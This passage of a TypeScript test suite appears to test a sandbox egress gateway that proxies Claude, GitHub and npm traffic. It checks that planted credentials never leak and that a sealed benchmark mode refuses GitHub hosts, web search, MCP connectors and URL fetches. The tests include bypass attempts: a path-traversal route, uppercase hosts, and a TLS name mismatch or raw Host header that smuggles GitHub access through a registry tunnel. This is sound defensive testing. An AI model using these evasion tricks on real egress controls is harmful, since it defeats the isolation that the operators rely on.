    await send(started.port, "GET", "/npm/left-pad", sneaky);
    await send(started.port, "POST", "/github/kobikis/app.git/git-receive-pack", sneaky);

    expect(upstreams.received).toHaveLength(4);
    for (const forwarded of upstreams.received) expect(plantedIn(JSON.stringify(forwarded.headers)).filter((name) => name === "KEY"), forwarded.host).toEqual([]);
    const logText = JSON.stringify(logs);
    expect(plantedIn(logText)).toEqual([]);
    for (const pathPart of ["v1", "messages", "kobikis", "info/refs", "user", "left-pad", "receive-pack"]) expect(logText).not.toContain(pathPart);
    for (const entry of logs) expect(Object.keys(entry).sort()).toEqual(entry.reason === undefined ? ["host", "outcome"] : ["host", "outcome", "reason"]);
  });

  it("sends each token only to its own host", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com", "github.com", "api.github.com", "registry.npmjs.org"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });
    const auth = { authorization: `Bearer ${KEY}` };

    await send(started.port, "POST", "/anthropic/v1/messages", auth, "{}");
    await send(started.port, "GET", "/github/kobikis/app.git/info/refs?service=git-upload-pack", auth);
    await send(started.port, "GET", "/github-api/user", auth);
    await send(started.port, "GET", "/npm/left-pad", auth);

    const leaked = (host: string) => plantedIn(JSON.stringify(upstreams.received.filter((r) => r.host === host).map((r) => [r.headers, r.url, r.body])));
    expect(leaked("api.anthropic.com")).toEqual(["CLAUDE_TOKEN"]);
    expect(leaked("github.com")).toEqual([]); // base64 in HTTP Basic
    expect(leaked("api.github.com")).toEqual(["GITHUB_TOKEN"]);
    expect(leaked("registry.npmjs.org")).toEqual([]);
  });
});

describe("the factory's Brain MCP server through the gateway", () => {
  it("forwards only the MCP endpoint, with the sandbox's MCP token and not the gateway key", async () => {
    const upstreams = await fakeUpstreams(["factory"]);
    const { gateway: started } = await gateway({ upstream: () => "http://127.0.0.1:1", brainMcpUrl: `${upstreams.upstream("factory")}/api/mcp` });

    const mcp = await send(started.port, "POST", "/brain-mcp", { authorization: `Bearer ${BRAIN_TOKEN}`, "x-key": KEY }, '{"jsonrpc":"2.0"}');
    const sideways = await send(started.port, "POST", "/brain-mcp/../api/commands", { authorization: `Bearer ${BRAIN_TOKEN}` }, "{}");

    expect([mcp.status, sideways.status]).toEqual([200, 404]);
    expect(upstreams.received.map((r) => [r.method, r.url, r.headers.authorization, r.headers["x-key"]])).toEqual([["POST", "/api/mcp", `Bearer ${BRAIN_TOKEN}`, undefined]]);
  });
});

describe("the sandbox gateway with a key per turn (a Run keeps the Claude credential it started with)", () => {
  const TURN_KEY = "sf-gateway-turn-PLANTED-TURN-KEY";
  /** Built at runtime so no key-shaped literal sits in the source: the key a newer Run started with. */
  const NEWER_KEY = ["sk-ant-api03-", "PLANTED-NEWER-API-KEY"].join("");

  it("adds the turn's own Claude credential, and the factory's GitHub token, to requests carrying the turn's key", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com", "api.github.com"]);
    const turnKeys = new Map([[TURN_KEY, { anthropicApiKey: NEWER_KEY }]]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, credentials: { anthropicApiKey: API_KEY, github: GITHUB_TOKEN }, turnKeys });

    await send(started.port, "POST", "/anthropic/v1/messages", { "x-api-key": TURN_KEY, "x-turn": TURN_KEY }, "{}");
    await send(started.port, "POST", "/anthropic/v1/messages", { "x-api-key": KEY }, "{}");
    await send(started.port, "GET", "/github-api/repos/o/r", { authorization: `Bearer ${TURN_KEY}` });

    expect(upstreams.received.map((r) => [r.host, r.headers["x-api-key"], r.headers.authorization])).toEqual([
      ["api.anthropic.com", NEWER_KEY, undefined],
      ["api.anthropic.com", API_KEY, undefined],
      ["api.github.com", undefined, `Bearer ${GITHUB_TOKEN}`],
    ]);
    // A header that held the turn's key never reaches the host.
    expect(JSON.stringify(upstreams.received)).not.toContain(TURN_KEY);
  });

  it("sends a turn's subscription token as a bearer token, and refuses a turn without a Claude credential", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const turnKeys = new Map<string, { anthropicApiKey?: string; claudeOAuthToken?: string }>([
      [TURN_KEY, { claudeOAuthToken: CLAUDE_TOKEN }],
      ["sf-gateway-turn-EMPTY", {}],
    ]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, credentials: { github: GITHUB_TOKEN }, turnKeys });

    await send(started.port, "POST", "/anthropic/v1/messages", { authorization: `Bearer ${TURN_KEY}` }, "{}");
    const none = await send(started.port, "POST", "/anthropic/v1/messages", { "x-api-key": "sf-gateway-turn-EMPTY" }, "{}");

    expect(upstreams.received.map((r) => r.headers.authorization)).toEqual([`Bearer ${CLAUDE_TOKEN}`]);
    expect(none.status).toBe(503);
  });

  it("refuses a turn's key once the turn is over and its key released", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const turnKeys = new Map([[TURN_KEY, { anthropicApiKey: NEWER_KEY }]]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, turnKeys });

    turnKeys.delete(TURN_KEY);
    const reply = await send(started.port, "POST", "/anthropic/v1/messages", { "x-api-key": TURN_KEY }, "{}");

    expect(reply.status).toBe(401);
    expect(upstreams.received).toEqual([]);
  });
});

describe("a sealed gateway (a Benchmark's): nothing on GitHub or the web can be looked up", () => {
  const KEYED = { authorization: `Bearer ${KEY}`, "content-type": "application/json" };
  const SEALED = { sealed: true, allow: BENCHMARK_EGRESS_ALLOW } as const;
  /** Every host GitHub serves code, pages, packages or downloads from that a tool might try. */
  const GITHUB_HOSTS = [
    "github.com",
    "api.github.com",
    "codeload.github.com",
    "gist.github.com",
    "uploads.github.com",
    "raw.githubusercontent.com",
    "objects.githubusercontent.com",
    "release-assets.githubusercontent.com",
    "media.githubusercontent.com",
    "patch-diff.githubusercontent.com",
    "github.githubassets.com",
    "kobikis.github.io",
    "npm.pkg.github.com",
    "maven.pkg.github.com",
    "ghcr.io",
    "pkg-containers.githubusercontent.com",
  ];

  async function sealed(options: Partial<SandboxGatewayOptions> = {}) {
    const upstreams = await fakeUpstreams(["api.anthropic.com", "registry.npmjs.org", "github.com", "api.github.com"]);
    const started = await gateway({ ...SEALED, upstream: upstreams.upstream, ...options });
    return { ...started, received: upstreams.received };
  }

  const messages = (body: Record<string, unknown>) => JSON.stringify({ model: "claude-sonnet-5-5", max_tokens: 100, messages: [{ role: "user", content: "hi" }], ...body });

  it("refuses git and GitHub's API by route, with or without the key, even when the allowlist names GitHub", async () => {
    for (const allow of [BENCHMARK_EGRESS_ALLOW, DEFAULT_EGRESS_ALLOW]) {
      const { gateway: started, received } = await sealed({ allow });

      const replies = [
        await send(started.port, "GET", "/github/kobikis/example-app.git/info/refs?service=git-upload-pack", KEYED),
        await send(started.port, "POST", "/github/kobikis/example-app.git/git-upload-pack", {}, "0000"),
        await send(started.port, "GET", "/github/kobikis/example-app/pull/7.diff"),
        await send(started.port, "GET", "/github-api/repos/kobikis/example-app/pulls/7", KEYED),
        await send(started.port, "POST", "/github-api/graphql", KEYED, '{"query":"{ viewer { login } }"}'),
      ];

      expect(replies.map((reply) => reply.status)).toEqual(Array(5).fill(403));
      expect(received).toEqual([]);
    }
  });

  it.each(GITHUB_HOSTS)("refuses a tunnel to %s, even when the allowlist names it", async (host) => {
    const connected: string[] = [];
    const connect = (to: string) => (connected.push(to), netConnect(1, "127.0.0.1"));
    for (const allow of [BENCHMARK_EGRESS_ALLOW, [...BENCHMARK_EGRESS_ALLOW, host, `*.${host.split(".").slice(1).join(".")}`]]) {
      const { gateway: started } = await sealed({ allow, connect });
      const lower = await tunnel(started.port, `${host}:443`);
      const upper = await tunnel(started.port, `${host.toUpperCase()}:443`);
      lower.socket.destroy();
      upper.socket.destroy();
      expect([lower.statusLine, upper.statusLine]).toEqual(Array(2).fill("HTTP/1.1 403 Forbidden"));
    }
    expect(connected).toEqual([]);
  });

  it("forwards a Claude Code request with its own tools, its long history, a token count and a look at the models", async () => {
    const { gateway: started, received } = await sealed();
    const body = messages({
      // Words, tool inputs and schemas that only look like what is refused.
      system: [{ type: "text", text: 'Never send {"type":"web_search_20250305"}.' }],
      messages: [
        { role: "user", content: [{ type: "text", text: "Fix it." }, { type: "image", source: { type: "base64", media_type: "image/png", data: "AAAA" } }] },
        { role: "assistant", content: [{ type: "tool_use", id: "t1", name: "Write", input: { tools: [{ type: "web_search_20250305" }], source: { type: "url", url: "https://example.com" }, mcp_servers: [] } }] },
        { role: "user", content: [{ type: "tool_result", tool_use_id: "t1", content: [{ type: "text", text: "ok" }] }] },
      ],
      tools: [
        { name: "Bash", input_schema: { type: "object", properties: { tools: { type: "string" }, mcp_servers: { type: "string" } } } },
        { type: "custom", name: "Read", input_schema: { type: "object" }, input_examples: [{ tools: "x" }] },
      ],
      context_management: { edits: [{ type: "clear_tool_uses_20250919" }, { type: "compact_20260112" }] },
      output_config: { effort: "high", format: { type: "json_schema", schema: { type: "object", properties: { tools: { type: "array" } } } } },
    });

    const replies = [
      await send(started.port, "POST", "/anthropic/v1/messages?beta=true", KEYED, body),
      await send(started.port, "POST", "/anthropic/v1/messages/count_tokens?beta=true", KEYED, body),
      await send(started.port, "GET", "/anthropic/v1/models", KEYED),
      await send(started.port, "GET", "/anthropic/v1/models/claude-sonnet-5-5", KEYED),
    ];

    expect(replies.map((reply) => reply.status)).toEqual([200, 200, 200, 200]);
    expect(received[0]!.body).toBe(body);
  });

  it.each([
    ["web search", { tools: [{ type: "web_search_20250305", name: "web_search", max_uses: 8 }] }],
    ["a newer web search", { tools: [{ name: "Bash", input_schema: {} }, { type: "web_search_20260209", name: "web_search" }] }],
    ["web search by a version-less name", { tools: [{ type: "web_search", name: "web_search" }] }],
    ["web fetch", { tools: [{ type: "web_fetch_20260209", name: "web_fetch" }] }],
    ["a newer web fetch", { tools: [{ type: "web_fetch_20260318", name: "web_fetch" }] }],
    ["code execution, which web search's results can be filtered in", { tools: [{ type: "code_execution_20260521", name: "code_execution" }] }],
    ["an MCP connector's tools", { tools: [{ type: "mcp_toolset", mcp_server_name: "search" }] }],
    ["an MCP connector", { mcp_servers: [{ type: "url", url: "https://mcp.example.com", name: "search" }] }],
    ["tools that aren't a list", { tools: { type: "web_search_20250305", name: "web_search" } }],
    ["web search added by a later message", { messages: [{ role: "user", content: "hi" }, { role: "system", content: [{ type: "tool_addition", tool: { type: "web_search_20260209", name: "web_search" } }] }] }],
    ["an MCP connector added by a later message", { messages: [{ role: "user", content: "hi" }, { role: "system", content: [{ type: "tool_addition", tool: { type: "mcp_toolset", mcp_server_name: "search" } }] }] }],
    ["web search for a fallback model", { fallbacks: [{ model: "claude-opus-4-8", tools: [{ type: "web_search_20260209", name: "web_search" }] }] }],
    ["an image Anthropic would fetch", { messages: [{ role: "user", content: [{ type: "image", source: { type: "url", url: "https://example.com/a.png" } }] }] }],
    ["a document Anthropic would fetch", { messages: [{ role: "user", content: [{ type: "document", source: { type: "url", url: "https://example.com/a.pdf" } }] }] }],
    [
      "a document Anthropic would fetch, inside a tool's result",
      { messages: [{ role: "user", content: [{ type: "tool_result", tool_use_id: "t1", content: [{ type: "document", source: { type: "url", url: "https://example.com/a.pdf" } }] }] }] },
    ],
  ])("refuses %s, on messages and token counts alike", async (_name, body) => {
    const { gateway: started, received } = await sealed();

    const replies = [
      await send(started.port, "POST", "/anthropic/v1/messages", KEYED, messages(body)),
      await send(started.port, "POST", "/anthropic/v1/messages/count_tokens", KEYED, messages(body)),
    ];

    expect(replies.map((reply) => reply.status)).toEqual([403, 403]);
    expect(received).toEqual([]);
  });

  it("refuses the rest of Anthropic's API: batches, files, agents that Anthropic runs, and the account's own MCP connectors", async () => {
    const { gateway: started, received } = await sealed();
    const batch = JSON.stringify({ requests: [{ custom_id: "a", params: JSON.parse(messages({ tools: [{ type: "web_search_20260209", name: "web_search" }] })) }] });

    const replies = [
      await send(started.port, "POST", "/anthropic/v1/messages/batches", KEYED, batch),
      await send(started.port, "GET", "/anthropic/v1/messages/batches", KEYED),
      await send(started.port, "GET", "/anthropic/v1/files/file_1/content", KEYED),
      await send(started.port, "POST", "/anthropic/v1/agents", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/sessions", KEYED, "{}"),
      await send(started.port, "GET", "/anthropic/v1/mcp_servers?limit=1000", KEYED),
      await send(started.port, "GET", "/anthropic/v1/messages", KEYED),
      await send(started.port, "POST", "/anthropic/v1/models", KEYED, "{}"),
    ];

    expect(replies.map((reply) => reply.status)).toEqual(Array(8).fill(403));
    expect(received).toEqual([]);
  });

  it("still forwards npm's registry, reads only", async () => {
    const { gateway: started, received } = await sealed();

    const read = await send(started.port, "GET", "/npm/left-pad/-/left-pad-1.3.0.tgz");
    const publish = await send(started.port, "PUT", "/npm/left-pad", {}, "{}");

    expect([read.status, publish.status]).toEqual([200, 403]);
    expect(received.map(({ host, url }) => [host, url])).toEqual([["registry.npmjs.org", "/left-pad/-/left-pad-1.3.0.tgz"]]);
  });

  /** A tunnel to `to`, then a real TLS handshake in it that asks for `servername`: how many bytes the far end got. */
  async function handshake(to: string, servername: string | undefined, firstBytes?: string): Promise<{ statusLine: string; reached: number; logs: GatewayLogEntry[] }> {
    let reached = 0;
    let answered = () => {};
    const settled = new Promise<void>((resolve) => (answered = resolve));
    const registry = createNetServer((socket) => {
      socket.on("error", () => {});
      socket.on("data", (chunk: Buffer) => {
        reached += chunk.length;
        socket.destroy();
      });
    });
    const port = await listening(registry);
    closers.push(() => new Promise((resolve) => registry.close(() => resolve())));
    const { gateway: started, logs } = await sealed({ connect: () => netConnect(port, "127.0.0.1") });
    const { statusLine, socket } = await tunnel(started.port, `${to}:443`);
    socket.on("error", () => {}).on("close", answered);
    if (firstBytes !== undefined) socket.write(firstBytes), socket.resume();
    else tlsConnect({ socket, ...(servername !== undefined && { servername }) }).on("error", answered);
    await settled;
    return { statusLine, reached, logs };
  }

  it.each(["pypi.org", "files.pythonhosted.org", "registry.yarnpkg.com"])("still tunnels to %s", async (host) => {
    const { statusLine, reached, logs } = await handshake(host, host);

    expect(statusLine).toBe("HTTP/1.1 200 Connection Established");
    expect(reached).toBeGreaterThan(100);
    expect(logs).toEqual([{ host, outcome: "tunnelled" }]);
  });

  it("waits for the whole of a TLS greeting that arrives in pieces", async () => {
    const greeting = await new Promise<Buffer>((resolve) => {
      const recorder = createNetServer((socket) => socket.on("error", () => {}).once("data", (chunk: Buffer) => (resolve(chunk), socket.destroy())));
      void listening(recorder).then((port) => tlsConnect({ port, host: "127.0.0.1", servername: "pypi.org" }).on("error", () => recorder.close()));
    });
    const got: Buffer[] = [];
    const registry = createNetServer((socket) => socket.on("error", () => {}).on("data", (chunk: Buffer) => (got.push(chunk), socket.write("hello back"))));
    const port = await listening(registry);
    closers.push(() => new Promise((resolve) => registry.close(() => resolve())));
    const { gateway: started } = await sealed({ connect: () => netConnect(port, "127.0.0.1") });
    const { socket } = await tunnel(started.port, "pypi.org:443");
    const answer = new Promise<string>((resolve) => socket.once("data", (chunk: Buffer) => resolve(chunk.toString())));
    socket.resume();

    for (const piece of [greeting.subarray(0, 3), greeting.subarray(3, 60), greeting.subarray(60)]) {
      expect(got).toEqual([]);
      socket.write(piece);
      await new Promise((resolve) => setTimeout(resolve, 20));
    }

    expect(await answer).toBe("hello back");
    expect(Buffer.concat(got).equals(greeting)).toBe(true);
    socket.destroy();
  });

  it("cuts a tunnel to a registry whose TLS asks for another host: a CDN serves GitHub's downloads on the same addresses", async () => {
    const other = await handshake("pypi.org", "raw.githubusercontent.com");
    const unnamed = await handshake("pypi.org", undefined);
    const plain = await handshake("pypi.org", undefined, "GET / HTTP/1.1\r\nHost: raw.githubusercontent.com\r\n\r\n");

    expect([other.reached, unnamed.reached, plain.reached]).toEqual([0, 0, 0]);
    for (const { logs } of [other, unnamed, plain]) {
      expect(logs).toEqual([{ host: "pypi.org", outcome: "refused", reason: "the tunnel's TLS doesn't ask for its host" }]);
    }
  });

  it("reaches no Brain and no MCP connection it wasn't given", async () => {
    const { gateway: started } = await sealed();

    const brain = await send(started.port, "POST", "/brain-mcp", KEYED, "{}");
    const connection = await send(started.port, "POST", "/mcp/search", KEYED, "{}");

    expect([brain.status, connection.status]).toEqual([404, 404]);
  });
});
